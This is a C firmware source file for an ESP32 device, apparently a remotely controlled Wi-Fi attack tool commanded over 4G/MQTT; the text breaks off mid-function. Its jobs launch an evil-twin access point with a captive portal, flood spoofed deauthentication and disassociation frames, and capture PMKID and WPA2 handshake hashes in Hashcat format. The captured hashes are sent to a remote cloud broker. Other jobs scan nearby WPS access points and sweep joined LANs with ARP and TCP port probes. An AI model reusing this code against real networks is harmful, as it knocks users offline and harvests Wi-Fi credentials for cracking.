#include <errno.h>
#include <fcntl.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include "lwip/sockets.h"
#include "lwip/netif.h"
#include "lwip/etharp.h"
#include "lwip/tcpip.h"
#include "esp_log.h"
#include "esp_attr.h"
#include "esp_wifi.h"
#include "esp_event.h"
#include "esp_netif.h"
#include "esp_netif_net_stack.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/event_groups.h"
#include "cJSON.h"
#include "radio.h"
#include "jobs.h"
#include "portal.h"
#include "eapol.h"
#include "wps.h"
#include "cloud.h"
#include "app_config.h"

// F15 : travaux exécutés par radio_task. Ils ne touchent ni au mode Wi-Fi (fait par l'arbitre)
// ni au scan : ils utilisent la radio qui leur est prêtée, puis rendent la main.

static const char *TAG = "jobs";

/* ------------------------------ Portail ------------------------------- */

struct portal_arg {
    char ssid[33];
};

_Static_assert(sizeof(struct portal_arg) <= RADIO_JOB_ARG_MAX, "paramètres evil trop grands pour la file");

static esp_err_t job_evil(void *arg)
{
    const struct portal_arg *a = (const struct portal_arg *)arg;
    const char *ssid = (a != NULL) ? a->ssid : AP_SSID;
    esp_err_t e = portal_wifi_start(ssid, 0);
    if (e != ESP_OK) {
        return e;
    }
    e = portal_dns_start();
    if (e != ESP_OK) {
        portal_wifi_stop();
        return e;
    }
    e = portal_http_start();
    if (e != ESP_OK) {
        portal_dns_stop();
        portal_wifi_stop();
        return e;
    }
    ESP_LOGW(TAG, "evil twin : SoftAP \"%s\" sur %s", ssid, PORTAL_AP_IP_ADDR);
    // Portail captif seul : l'activité des clients passe par la page de connexion, son absence
    // depuis MAINT_TIMEOUT_S suffit à solder le travail (l'échéance de l'arbitre le borne aussi).
    while (!radio_should_stop()) {
        if (portal_idle_s() >= (uint32_t)MAINT_TIMEOUT_S) {
            ESP_LOGI(TAG, "portail inactif depuis %d s : fermeture", MAINT_TIMEOUT_S);
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(500));
        radio_wdt_reset();
    }
    // Nettoyage identique sur resume, échéance de l'arbitre et échec partiel : le portail d'abord,
    // puis le DNS captif et la radio.
    portal_http_stop();
    portal_dns_stop();
    portal_wifi_stop();
    return ESP_OK;
}

/* ------------------------------- Pause -------------------------------- */

static esp_err_t job_idle(void *arg)
{
    (void)arg;
    while (!radio_should_stop()) {
        vTaskDelay(pdMS_TO_TICKS(500));
        radio_wdt_reset();
    }
    return ESP_OK;
}

/* ------------------------------- Deauth -------------------------------- */

struct deauth_arg {
    uint8_t bssid[6];
    uint8_t client[6];
    bool have_client;
    uint8_t channel;
    uint32_t dur_s;
};

_Static_assert(sizeof(struct deauth_arg) <= RADIO_JOB_ARG_MAX, "paramètres deauth trop grands pour la file");

static bool parse_mac(const char *s, uint8_t out[6])
{
    if (s == NULL || strlen(s) < 17) {
        return false;
    }
    for (int i = 0; i < 6; i++) {
        unsigned v = 0;
        for (int k = 0; k < 2; k++) {
            char c = s[i * 3 + k];
            unsigned d;
            if (c >= '0' && c <= '9') {
                d = (unsigned)(c - '0');
            } else if (c >= 'a' && c <= 'f') {
                d = (unsigned)(c - 'a' + 10);
            } else if (c >= 'A' && c <= 'F') {
                d = (unsigned)(c - 'A' + 10);
            } else {
                return false;
            }
            v = (v << 4) | d;
        }
        if (i < 5 && s[i * 3 + 2] != ':') {
            return false;
        }
        out[i] = (uint8_t)v;
    }
    return true;
}

static int build_mgmt(uint8_t f[26], uint8_t subtype, const uint8_t bssid[6],
                      const uint8_t da[6], uint16_t seq, uint8_t reason)
{
    memset(f, 0, 26);
    f[0] = subtype;                                // 0xC0 deauth, 0xA0 disassoc
    f[1] = 0x00;
    memcpy(f + 4, da, 6);                          // destinataire
    memcpy(f + 10, bssid, 6);                      // émetteur = BSSID usurpé
    memcpy(f + 16, bssid, 6);                      // BSSID
    f[22] = (uint8_t)((seq & 0x0F) << 4);
    f[23] = (uint8_t)(seq >> 4);
    f[24] = reason;
    return 26;
}

static esp_err_t job_deauth(void *arg)
{
    const struct deauth_arg *a = (const struct deauth_arg *)arg;
    esp_err_t e = esp_wifi_set_channel(a->channel, WIFI_SECOND_CHAN_NONE);
    if (e != ESP_OK) {
        ESP_LOGE(TAG, "deauth : canal %u refusé (%s)", (unsigned)a->channel, esp_err_to_name(e));
        return e;
    }
    static const uint8_t bcast[6] = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
    uint8_t frame[26];
    uint16_t seq = 0;
    uint32_t sent = 0, tx_total = 0, tx_err = 0;
    esp_err_t first_err = ESP_OK;
    int64_t end = esp_timer_get_time() + (int64_t)a->dur_s * 1000000;
    ESP_LOGW(TAG, "deauth : %02x:%02x:%02x:%02x:%02x:%02x canal %u, %u s",
             (unsigned)a->bssid[0], (unsigned)a->bssid[1], (unsigned)a->bssid[2],
             (unsigned)a->bssid[3], (unsigned)a->bssid[4], (unsigned)a->bssid[5],
             (unsigned)a->channel, (unsigned)a->dur_s);
    while (!radio_should_stop() && esp_timer_get_time() < end) {
        for (int i = 0; i < DEAUTH_BURST; i++) {
            esp_err_t tx;
            tx_total++;
            build_mgmt(frame, 0xC0, a->bssid, bcast, seq++, 7);          // deauth broadcast
            tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
            if (tx != ESP_OK) { tx_err++; if (first_err == ESP_OK) first_err = tx; }
            tx_total++;
            build_mgmt(frame, 0xA0, a->bssid, bcast, seq++, 8);          // disassoc broadcast
            tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
            if (tx != ESP_OK) { tx_err++; if (first_err == ESP_OK) first_err = tx; }
            if (a->have_client) {
                tx_total++;
                build_mgmt(frame, 0xC0, a->bssid, a->client, seq++, 7);
                tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
                if (tx != ESP_OK) { tx_err++; if (first_err == ESP_OK) first_err = tx; }
                tx_total++;
                build_mgmt(frame, 0xA0, a->bssid, a->client, seq++, 8);
                tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
                if (tx != ESP_OK) { tx_err++; if (first_err == ESP_OK) first_err = tx; }
            }
            if (i + 1 < DEAUTH_BURST) {                                  // pas d'attente après la rafale
                vTaskDelay(pdMS_TO_TICKS(DEAUTH_BURST_MS));
            }
        }
        sent += DEAUTH_BURST;
        // DEAUTH_PERIOD_MS est l'écart entre deux rafales (fin de l'une, début de la suivante),
        // pas une période début-à-début : une rafale dure (DEAUTH_BURST - 1) * DEAUTH_BURST_MS,
        // soit 300 ms ici. Retrancher DEAUTH_BURST * DEAUTH_BURST_MS (320 ms) de DEAUTH_PERIOD_MS
        // (100 ms) donnait donc toujours le plancher de 1 ms : c'est la pause elle-même qu'on applique.
        vTaskDelay(pdMS_TO_TICKS(DEAUTH_PERIOD_MS));
        radio_wdt_reset();
    }
    // sent ne compte que les rafales complètes : une rafale interrompue n'est ni un succès ni un échec.
    uint32_t tx_ok = tx_total - tx_err;
    // Aucune rafale (arrêt immédiat) n'est pas un échec ; en revanche, si toutes les émissions d'une
    // rafale ont échoué, l'erreur doit remonter au lieu d'un ESP_OK trompeur.
    esp_err_t ret = (sent > 0 && tx_ok == 0 && first_err != ESP_OK) ? first_err : ESP_OK;
    if (ret != ESP_OK) {
        ESP_LOGE(TAG, "deauth : aucune trame transmise sur %u tentative(s) (%s)", tx_total,
                 esp_err_to_name(ret));
    } else {
        ESP_LOGW(TAG, "deauth : terminé, %u cycles, %u/%u tx ok, %u erreur(s)%s%s", sent, tx_ok, tx_total,
                 tx_err, first_err != ESP_OK ? ", premier code " : "",
                 first_err != ESP_OK ? esp_err_to_name(first_err) : "");
    }
    return ret;
}

/* -------------------------------- PMKID -------------------------------- */

struct pmkid_arg {
    uint8_t bssid[6];
    uint8_t channel;
    uint32_t timeout_s;
    char ssid[33];
};

_Static_assert(sizeof(struct pmkid_arg) <= RADIO_JOB_ARG_MAX, "paramètres pmkid trop grands pour la file");

static esp_err_t job_pmkid(void *arg)
{
    const struct pmkid_arg *a = (const struct pmkid_arg *)arg;
    eapol_capture_t res;
    esp_err_t e = eapol_pmkid_capture(a->bssid, a->ssid, a->channel, a->timeout_s, &res);
    const bool found = (e == ESP_OK);
    esp_err_t pub = cloud_publish_pmkid(a->bssid, a->ssid, found ? res.hash : "", found);
    if (pub != ESP_OK) {
        ESP_LOGW(TAG, "PMKID : publication de l'ack impossible (%s)", esp_err_to_name(pub));
    }
    if (found) {
        ESP_LOGI(TAG, "PMKID : %s", res.hash);   // ligne recopiable à la main depuis le moniteur
    }
    return e;
}

/* --------------------------- Handshake WPA2 ---------------------------- */

// Capture d'une paire M1+M2 (Hashcat 22000 type 02) : le moteur EAPOL fixe le canal, écoute en
// promiscuous et réveille les clients déjà associés par des rafales de deauth (même trame 0xC0 que
// le travail deauth). Aucune association et aucune phase PMKID. Le hash est publié sur ack par
// cloud_publish_handshake().

struct handshake_arg {
    uint8_t bssid[6];
    uint8_t channel;
    uint32_t timeout_s;
    char ssid[33];
};

_Static_assert(sizeof(struct handshake_arg) <= RADIO_JOB_ARG_MAX, "paramètres handshake trop grands pour la file");

static void mac_str(char *out, const uint8_t mac[6])
{
    static const char HEX[] = "0123456789abcdef";
    for (int i = 0; i < 6; i++) {
        out[i * 3] = HEX[mac[i] >> 4];
        out[i * 3 + 1] = HEX[mac[i] & 0x0F];
        out[i * 3 + 2] = (i < 5) ? ':' : '\0';
    }
}

static esp_err_t job_handshake(void *arg)
{
    const struct handshake_arg *a = (const struct handshake_arg *)arg;
    eapol_capture_t res;
    esp_err_t e = eapol_handshake_capture(a->bssid, a->ssid, a->channel, a->timeout_s, &res);
    if (e != ESP_OK) {
        ESP_LOGW(TAG, "handshake : aucune paire M1+M2 sur « %s » (%s)", a->ssid, esp_err_to_name(e));
        return e;
    }
    char bssid_str[18];
    char sta_str[18];
    mac_str(bssid_str, res.bssid);
    mac_str(sta_str, res.sta);
    ESP_LOGW(TAG, "handshake : paire M1+M2 capturée (client %s)", sta_str);
    const esp_err_t pub = cloud_publish_handshake(bssid_str, a->ssid, sta_str, res.hash);
    if (pub != ESP_OK) {
        ESP_LOGW(TAG, "handshake : publication du hash impossible (%s)", esp_err_to_name(pub));
    }
    return e;
}

/* -------------------------------- WPS ---------------------------------- */

// F15 : détection passive des paramètres WPS. Le travail écoute les beacons et réponses de sonde
// du canal ciblé et relève l'IE 221 (WPS 1.0) de chaque AP qui l'annonce : aucune émission,
// aucune association et aucune écriture NVS. Le relevé est publié sur ack avec cmd:"wps".

struct wps_arg {
    uint8_t bssid[6];                 // AP visé (classé en tête du relevé)
    uint8_t channel;
    uint32_t dur_s;
};

_Static_assert(sizeof(struct wps_arg) <= RADIO_JOB_ARG_MAX, "paramètres wps trop grands pour la file");

// L'arbitre sérialise les travaux : un seul relevé WPS vit à la fois, mais sa taille dépasse la
// pile de radio_task (-Wstack-usage=1536). Le callback promiscuous y écrit pendant la fenêtre.
static wps_result_t s_wps_res;

// Relevé borné publié sur ecole/<id>/ack : un objet par AP, aucune trame brute.
static void wps_publish(const struct wps_arg *a, const wps_result_t *res, esp_err_t err)
{
    cJSON *o = cJSON_CreateObject();
    if (o == NULL) {
        ESP_LOGE(TAG, "wps : relevé JSON impossible à allouer");
        return;
    }
    char target[18];
    mac_str(target, a->bssid);
    cJSON_AddStringToObject(o, "cmd", "wps");
    cJSON_AddBoolToObject(o, "ok", err == ESP_OK);
    if (err != ESP_OK) {
        cJSON_AddStringToObject(o, "err", esp_err_to_name(err));
    }
    cJSON_AddStringToObject(o, "bssid", target);
    cJSON_AddNumberToObject(o, "ch", a->channel);
    cJSON_AddNumberToObject(o, "dur", a->dur_s);
    cJSON_AddNumberToObject(o, "found", (uint32_t)res->n);
    cJSON *aps = cJSON_AddArrayToObject(o, "aps");
    for (size_t i = 0; aps != NULL && i < res->n; i++) {
        const wps_ap_t *ap = &res->ap[i];
        cJSON *e = cJSON_CreateObject();
        if (e == NULL) {
            break;
        }
        char mac[18];
        mac_str(mac, ap->bssid);
        cJSON_AddStringToObject(e, "bssid", mac);
        cJSON_AddNumberToObject(e, "ch", ap->channel);
        cJSON_AddNumberToObject(e, "rssi", ap->rssi);
        cJSON_AddStringToObject(e, "ssid", ap->ssid);
        cJSON_AddNumberToObject(e, "version", ap->info.version);
        cJSON_AddNumberToObject(e, "state", ap->info.state);
        cJSON_AddBoolToObject(e, "selected_registrar", ap->info.selected_registrar);
        cJSON_AddNumberToObject(e, "dp_id", ap->info.dp_id);
        cJSON_AddNumberToObject(e, "config_methods", ap->info.config_methods);
        cJSON_AddStringToObject(e, "manufacturer", ap->info.manufacturer);
        cJSON_AddStringToObject(e, "model", ap->info.model);
        cJSON_AddStringToObject(e, "device_name", ap->info.device_name);
        cJSON_AddBoolToObject(e, "locked", ap->info.locked);
        cJSON_AddItemToArray(aps, e);
    }
    char *const body = cJSON_PrintUnformatted(o);
    cJSON_Delete(o);
    if (body == NULL) {
        ESP_LOGE(TAG, "wps : relevé JSON impossible à formater");
        return;
    }
    const esp_err_t pub = cloud_publish_ack_json(body);
    cJSON_free(body);
    if (pub != ESP_OK) {
        ESP_LOGW(TAG, "wps : publication du relevé impossible (%s)", esp_err_to_name(pub));
    }
}

static esp_err_t job_wps(void *arg)
{
    const struct wps_arg *a = (const struct wps_arg *)arg;
    esp_err_t err = wps_scan(a->channel, a->dur_s, &s_wps_res);
    // AP visé en tête du relevé (même principe que la passerelle pour l'inventaire LAN).
    for (size_t i = 1; i < s_wps_res.n; i++) {
        if (memcmp(s_wps_res.ap[i].bssid, a->bssid, 6) == 0) {
            const wps_ap_t tmp = s_wps_res.ap[i];
            s_wps_res.ap[i] = s_wps_res.ap[0];
            s_wps_res.ap[0] = tmp;
            break;
        }
    }
    wps_publish(a, &s_wps_res, err);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "wps : fenêtre d'écoute non ouverte (%s)", esp_err_to_name(err));
        return err;
    }
    if (s_wps_res.n == 0) {
        ESP_LOGW(TAG, "wps : aucun AP WPS sur le canal %u en %u s", (unsigned)a->channel,
                 (unsigned)a->dur_s);
    }
    for (size_t i = 0; i < s_wps_res.n; i++) {
        const wps_ap_t *ap = &s_wps_res.ap[i];
        char mac[18];
        mac_str(mac, ap->bssid);
        ESP_LOGI(TAG, "wps : %s canal %u %d dBm « %s » · WPS 0x%02x état %u · %s%s",
                 mac, (unsigned)ap->channel, (int)ap->rssi, ap->ssid,
                 (unsigned)ap->info.version, (unsigned)ap->info.state,
                 ap->info.device_name[0] != '\0' ? ap->info.device_name : "(sans nom)",
                 ap->info.locked ? " · verrouillé" : "");
    }
    return ESP_OK;
}

/* -------------------------------- STA --------------------------------- */

#define BIT_GOT_IP  (1u << 0)
#define BIT_FAIL    (1u << 1)

struct sta_arg {
    char ssid[33];
    char pass[64];
    uint32_t timeout_s;
};

_Static_assert(sizeof(struct sta_arg) <= RADIO_JOB_ARG_MAX, "paramètres STA trop grands pour la file");
static EventGroupHandle_t s_sta_eg;

static void on_wifi_event(void *arg, esp_event_base_t base, int32_t id, void *data)
{
    (void)arg; (void)base; (void)data;
    if (id == WIFI_EVENT_STA_DISCONNECTED && s_sta_eg != NULL) {
        xEventGroupSetBits(s_sta_eg, BIT_FAIL);
    }
}

static void on_ip_event(void *arg, esp_event_base_t base, int32_t id, void *data)
{
    (void)arg; (void)base; (void)data;
    if (id == IP_EVENT_STA_GOT_IP && s_sta_eg != NULL) {
        xEventGroupSetBits(s_sta_eg, BIT_GOT_IP);
    }
}

// Association au réseau demandé puis attente du bail DHCP. Les gestionnaires d'évènements sont
// retirés avant le retour : l'appelant garde la connexion ouverte (travail lan) et rend la radio
// lui-même avec sta_down().
static esp_err_t sta_up(const char *ssid, const char *pass, uint32_t timeout_s)
{
    esp_err_t err = ESP_ERR_NO_MEM;

    s_sta_eg = xEventGroupCreate();
    if (s_sta_eg == NULL) {
        return ESP_ERR_NO_MEM;
    }
    err = esp_event_handler_register(WIFI_EVENT, WIFI_EVENT_STA_DISCONNECTED, on_wifi_event, NULL);
    if (err != ESP_OK) {
        vEventGroupDelete(s_sta_eg);
        s_sta_eg = NULL;
        return err;
    }
    err = esp_event_handler_register(IP_EVENT, IP_EVENT_STA_GOT_IP, on_ip_event, NULL);
    if (err != ESP_OK) {
        esp_event_handler_unregister(WIFI_EVENT, WIFI_EVENT_STA_DISCONNECTED, on_wifi_event);
        vEventGroupDelete(s_sta_eg);
        s_sta_eg = NULL;
        return err;
    }

    wifi_config_t w = { 0 };
    strlcpy((char *)w.sta.ssid, ssid, sizeof w.sta.ssid);
    strlcpy((char *)w.sta.password, pass != NULL ? pass : "", sizeof w.sta.password);
    w.sta.threshold.authmode = WIFI_AUTH_OPEN;

    err = esp_wifi_set_config(WIFI_IF_STA, &w);
    if (err != ESP_OK) {
        goto done;
    }
    ESP_LOGW(TAG, "STA \"%s\" : tentative (le scan est en pause)", ssid);
    err = esp_wifi_connect();
    if (err != ESP_OK) {
        goto done;
    }

    const int64_t deadline = esp_timer_get_time() + (int64_t)timeout_s * 1000000;
    err = ESP_ERR_TIMEOUT;
    while (esp_timer_get_time() < deadline) {
        EventBits_t b = xEventGroupWaitBits(s_sta_eg, BIT_GOT_IP | BIT_FAIL, pdTRUE, pdFALSE,
                                            pdMS_TO_TICKS(1000));
        if (b & BIT_GOT_IP) {
            err = ESP_OK;
            break;
        }
        if (b & BIT_FAIL) {
            err = ESP_FAIL;
            break;
        }
        if (radio_should_stop()) {
            break;
        }
        radio_wdt_reset();
    }

done:
    // Désabonner AVANT de déconnecter : sinon l'évènement DISCONNECTED peut arriver sur un groupe détruit.
    esp_event_handler_unregister(IP_EVENT, IP_EVENT_STA_GOT_IP, on_ip_event);
    esp_event_handler_unregister(WIFI_EVENT, WIFI_EVENT_STA_DISCONNECTED, on_wifi_event);
    vEventGroupDelete(s_sta_eg);
    s_sta_eg = NULL;
    if (err != ESP_OK) {
        esp_wifi_disconnect();
    }
    return err;
}

// Rend la radio : déconnexion, configuration effacée et 4G de nouveau route par défaut (F15-T5).
static void sta_down(void)
{
    esp_wifi_disconnect();
    wifi_config_t clear = { 0 };                       // évite une reconnexion automatique après le travail
    esp_wifi_set_config(WIFI_IF_STA, &clear);
    esp_netif_t *ppp = esp_netif_get_handle_from_ifkey("PPP_DEF");   // clé de ESP_NETIF_DEFAULT_PPP()
    if (ppp != NULL) {
        esp_netif_set_default_netif(ppp);              // la 4G redevient la route par défaut (MQTT)
    }
}

static esp_err_t job_sta(void *arg)
{
    const struct sta_arg *a = arg;
    const esp_err_t err = sta_up(a->ssid, a->pass, a->timeout_s);
    ESP_LOGI(TAG, "STA \"%s\" : %s", a->ssid, esp_err_to_name(err));
    sta_down();
    return err;
}

/* --------------------------- Inventaire LAN ---------------------------- */

// F15 : une fois le bail DHCP obtenu sur WIFI_STA_DEF, on inventorie le réseau local autorisé
// (vérification de segmentation / AP isolation) : découverte ARP plafonnée à /24 puis sondage TCP
// de ports usuels depuis l'IP obtenue. Seul un résumé JSON remonte par la 4G (aucun relais de
// trafic) et PPP_DEF reste la route par défaut pour MQTT pendant tout le travail.

struct lan_arg {
    char ssid[33];
    char pass[64];
    uint32_t dur_s;
};

_Static_assert(sizeof(struct lan_arg) <= RADIO_JOB_ARG_MAX, "paramètres lan trop grands pour la file");

typedef struct {
    uint32_t ip;        // adresse en ordre hôte
    uint8_t mac[6];
    uint16_t ports;     // bit n = s_lan_ports[n] ouvert
    bool gw;            // passerelle par défaut
} lan_host_t;

struct lan_sock {
    int fd;             // -1 : emplacement libre
    uint8_t host;       // index dans s_lan_hosts
    uint8_t port;       // index dans s_lan_ports
    int64_t expires;    // échéance de la connexion (µs)
};

// Ports usuels d'un LAN de test : administration, DNS, web, partage de fichiers, bureau distant.
static const uint16_t s_lan_ports[] = { 22, 53, 80, 443, 445, 3389, 8080, 8443 };
#define LAN_PORT_COUNT ((uint8_t)(sizeof s_lan_ports / sizeof s_lan_ports[0]))
_Static_assert(sizeof s_lan_ports / sizeof s_lan_ports[0] <= 16,
               "un bit par port dans uint16_t");

// Table des hôtes du travail lan : statique, car l'arbitre sérialise les travaux (une seule tâche
// les exécute) et la pile de radio_task (RADIO_TASK_STACK) doit rester petite.
static lan_host_t s_lan_hosts[LAN_HOST_MAX];
static size_t s_lan_n;
static uint32_t s_lan_scanned;        // adresses interrogées par ARP (première passe)
static struct lan_sock s_lan_socks[LAN_SOCK_BATCH];

// La table ARP appartient au coeur lwIP : lecture et requêtes se font sous son verrou, comme le
// fait le thread tcpip (CONFIG_LWIP_TCPIP_CORE_LOCKING est actif sur ce projet).
#if LWIP_TCPIP_CORE_LOCKING
#define LAN_LWIP_LOCK()     LOCK_TCPIP_CORE()
#define LAN_LWIP_UNLOCK()   UNLOCK_TCPIP_CORE()
#else
#define LAN_LWIP_LOCK()     do { } while (0)
#define LAN_LWIP_UNLOCK()   do { } while (0)
#endif

// "…" -> "a.b.c.d" ; `n` doit valoir au moins 16 octets.
static const char *ip_str(char *b, size_t n, uint32_t ip)
{
    const unsigned a = (ip >> 24) & 0xFFu;
    const unsigned c = (ip >> 16) & 0xFFu;
    const unsigned d = (ip >> 8) & 0xFFu;
    const unsigned e = ip & 0xFFu;
    snprintf(b, n, "%u.%u.%u.%u", a, c, d, e);
    return b;
}

static uint8_t mask_prefix(uint32_t mask)
{
    uint8_t n = 0;
    while (n < 32 && (mask & (0x80000000u >> n)) != 0) {
        n++;
    }
    return n;
}

static lan_host_t *lan_host_find(uint32_t ip)
{
    for (size_t i = 0; i < s_lan_n; i++) {
        if (s_lan_hosts[i].ip == ip) {
            return &s_lan_hosts[i];
        }
    }
    return NULL;
}

static void lan_host_add(uint32_t ip, const uint8_t mac[6], bool gw)
{
    lan_host_t *h = lan_host_find(ip);
    if (h == NULL) {
        if (s_lan_n >= LAN_HOST_MAX) {
            return;              // table pleine : le résumé s'arrête aux premiers hôtes découverts
        }
        h = &s_lan_hosts[s_lan_n++];
        h->ip = ip;
        h->ports = 0;
    }
    memcpy(h->mac, mac, 6);
    if (gw) {
        h->gw = true;
    }
}

// La passerelle est sondée en premier : son état décide de l'interprétation de l'isolation.
static void lan_gw_first(uint32_t gw)
{
    lan_host_t *h = lan_host_find(gw);
    if (h == NULL || h == &s_lan_hosts[0]) {
        return;
    }
    const lan_host_t tmp = *h;
    *h = s_lan_hosts[0];
    s_lan_hosts[0] = tmp;
}

static void lan_reset(void)
{
    memset(s_lan_hosts, 0, sizeof s_lan_hosts);
    for (size_t i = 0; i < LAN_SOCK_BATCH; i++) {
        s_lan_socks[i].fd = -1;
    }
    s_lan_n = 0;
    s_lan_scanned = 0;
}

// Relève les voisins du sous-réseau présents dans la table ARP de lwIP (ARP_TABLE_SIZE entrées :
// elle est lue après chaque lot, sinon les réponses suivantes évinceraient les précédentes).
static void lan_arp_collect(struct netif *nif, uint32_t net, uint32_t mask, uint32_t gw)
{
    LAN_LWIP_LOCK();
    for (size_t i = 0; i < LAN_ARP_SLOTS; i++) {
        ip4_addr_t *ipa = NULL;
        struct netif *owner = NULL;
        struct eth_addr *eth = NULL;
        if (!etharp_get_entry(i, &ipa, &owner, &eth) || ipa == NULL || eth == NULL) {
            continue;
        }
        if (owner != nif) {
            continue;
        }
        const uint32_t ip = ntohl(ipa->addr);
        if ((ip & mask) != net) {
            continue;
        }
        lan_host_add(ip, eth->addr, ip == gw);
    }
    LAN_LWIP_UNLOCK();
}

// Découverte ARP bornée au /24 du bail : requêtes ARP par lots (table lwIP de 10 entrées),
// relevé après chaque lot et watchdog nourri à chaque attente.
static void lan_arp_sweep(struct netif *nif, uint32_t net, uint32_t mask, uint32_t self,
                          uint32_t gw, int64_t deadline)
{
    const uint32_t bcast = net | ~mask;
    for (int pass = 0; pass < LAN_ARP_PASSES && !radio_should_stop(); pass++) {
        unsigned sent = 0;
        for (uint32_t h = net + 1; h < bcast; h++) {
            if (h == self) {
                continue;
            }
            ip4_addr_t target;
            target.addr = htonl(h);
            LAN_LWIP_LOCK();
            (void)etharp_request(nif, &target);     // une requête ARP, aucun paquet IP en attente
            LAN_LWIP_UNLOCK();
            if (pass == 0) {
                s_lan_scanned++;
            }
            if (++sent % LAN_ARP_BATCH == 0) {
                vTaskDelay(pdMS_TO_TICKS(LAN_ARP_WAIT_MS));
                lan_arp_collect(nif, net, mask, gw);
                radio_wdt_reset();
                if (esp_timer_get_time() >= deadline) {
                    return;
                }
            }
        }
        vTaskDelay(pdMS_TO_TICKS(LAN_ARP_WAIT_MS));
        lan_arp_collect(nif, net, mask, gw);
        radio_wdt_reset();
    }
}

// Connexion TCP non bloquante depuis l'IP source du netif STA ; -1 si le socket est indisponible.
static int lan_sock_open(uint32_t src, uint32_t dst, uint16_t port)
{
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof sa);
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(src);
    sa.sin_port = 0;                                 // port source éphémère
    const int fd = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (fd < 0) {
        return -1;
    }
    if (bind(fd, (struct sockaddr *)&sa, sizeof sa) != 0) {
        close(fd);
        return -1;
    }
    const int fl = fcntl(fd, F_GETFL, 0);
    if (fl < 0 || fcntl(fd, F_SETFL, fl | O_NONBLOCK) < 0) {
        close(fd);
        return -1;
    }
    sa.sin_addr.s_addr = htonl(dst);
    sa.sin_port = htons(port);
    if (connect(fd, (struct sockaddr *)&sa, sizeof sa) != 0 && errno != EINPROGRESS) {
        close(fd);
        return -1;
    }
    return fd;
}

// Sondage des ports en petits lots : LAN_SOCK_BATCH connexions simultanées au plus, chacune bornée
// à LAN_SOCK_TIMEOUT_MS. Un port est retenu comme ouvert si connect() aboutit avant l'échéance.
static void lan_port_scan(uint32_t src, int64_t deadline)
{
    size_t hi = 0;                                   // hôte courant
    size_t pi = 0;                                   // port courant
    for (;;) {
        if (radio_should_stop() || esp_timer_get_time() >= deadline) {
            break;
        }
        for (size_t k = 0; k < LAN_SOCK_BATCH; k++) {
            while (hi < s_lan_n && pi >= LAN_PORT_COUNT) {
                hi++;
                pi = 0;
            }
            if (hi >= s_lan_n) {
                break;                               // plus aucun couple (hôte, port) à sonder
            }
            if (s_lan_socks[k].fd >= 0) {
                continue;                            // emplacement occupé
            }
            const int fd = lan_sock_open(src, s_lan_hosts[hi].ip, s_lan_ports[pi]);
            if (fd >= 0) {
                s_lan_socks[k].fd = fd;
                s_lan_socks[k].host = (uint8_t)hi;
                s_lan_socks[k].port = (uint8_t)pi;
                s_lan_socks[k].expires = esp_timer_get_time() + (int64_t)LAN_SOCK_TIMEOUT_MS * 1000;
            }
            pi++;
        }

        int active = 0;
        int maxfd = -1;
        fd_set wfds;
        fd_set efds;
        FD_ZERO(&wfds);
        FD_ZERO(&efds);
        for (size_t k = 0; k < LAN_SOCK_BATCH; k++) {
            if (s_lan_socks[k].fd < 0) {
                continue;
            }
            FD_SET(s_lan_socks[k].fd, &wfds);
            FD_SET(s_lan_socks[k].fd, &efds);   // lwIP signale un refus (RST) en exception, pas en écriture
            if (s_lan_socks[k].fd > maxfd) {
                maxfd = s_lan_socks[k].fd;
            }
            active++;
        }
        if (active == 0) {
            break;                                   // tous les sondages sont terminés
        }
        struct timeval tv = { .tv_sec = 0, .tv_usec = LAN_SOCK_POLL_MS * 1000 };
        const int ready = select(maxfd + 1, NULL, &wfds, &efds, &tv);
        const int64_t now = esp_timer_get_time();
        for (size_t k = 0; k < LAN_SOCK_BATCH; k++) {
            struct lan_sock *s = &s_lan_socks[k];
            if (s->fd < 0) {
                continue;
            }
            const bool writable = ready > 0 && FD_ISSET(s->fd, &wfds);
            const bool failed = ready > 0 && FD_ISSET(s->fd, &efds);
            if (writable || failed) {
                int err = 0;
                socklen_t len = sizeof err;
                if (writable && !failed && getsockopt(s->fd, SOL_SOCKET, SO_ERROR, &err, &len) == 0 &&
                    err == 0) {
                    s_lan_hosts[s->host].ports |= (uint16_t)(1u << s->port);
                }
                close(s->fd);
                s->fd = -1;
            } else if (now >= s->expires) {
                close(s->fd);                            // pas de réponse dans le délai : port fermé
                s->fd = -1;
            }
        }
        radio_wdt_reset();
    }
    for (size_t k = 0; k < LAN_SOCK_BATCH; k++) {
        if (s_lan_socks[k].fd >= 0) {
            close(s_lan_socks[k].fd);
            s_lan_socks[k].fd = -1;
        }
    }
}

// Statut d'isolation déduit de la découverte : la passerelle seule répondante est la signature
// d'un AP isolation (chaque client est isolé des autres, mais le routeur reste joignable).
static const char *lan_isolation(uint8_t prefix, bool gw_seen, size_t peers)
{
    if (prefix >= 31) {
        return "strict";        // bail /31 ou /32 : aucun voisin possible, client isolé
    }
    if (peers > 0) {
        return "non";           // au moins un autre hôte que la passerelle répond
    }
    if (gw_seen) {
        return "probable";      // seule la passerelle répond : AP isolation vraisemblable
    }
    return "inconnu";           // aucune réponse : lien ou sous-réseau douteux
}

// Résumé publié sur ecole/<id>/ack : hôtes, ports ouverts et statut d'isolation, rien de plus.
static void lan_publish(const struct lan_arg *a, uint32_t ip, uint32_t mask, uint32_t gw,
                        uint8_t prefix, const char *dns1, const char *dns2)
{
    char s_ip[18];
    char s_mask[18];
    char s_gw[18];
    ip_str(s_ip, sizeof s_ip, ip);
    ip_str(s_mask, sizeof s_mask, mask);
    ip_str(s_gw, sizeof s_gw, gw);

    bool gw_seen = false;
    size_t peers = 0;
    size_t open = 0;
    for (size_t i = 0; i < s_lan_n; i++) {
        if (s_lan_hosts[i].gw) {
            gw_seen = true;
        } else {
            peers++;
        }
        for (uint8_t p = 0; p < LAN_PORT_COUNT; p++) {
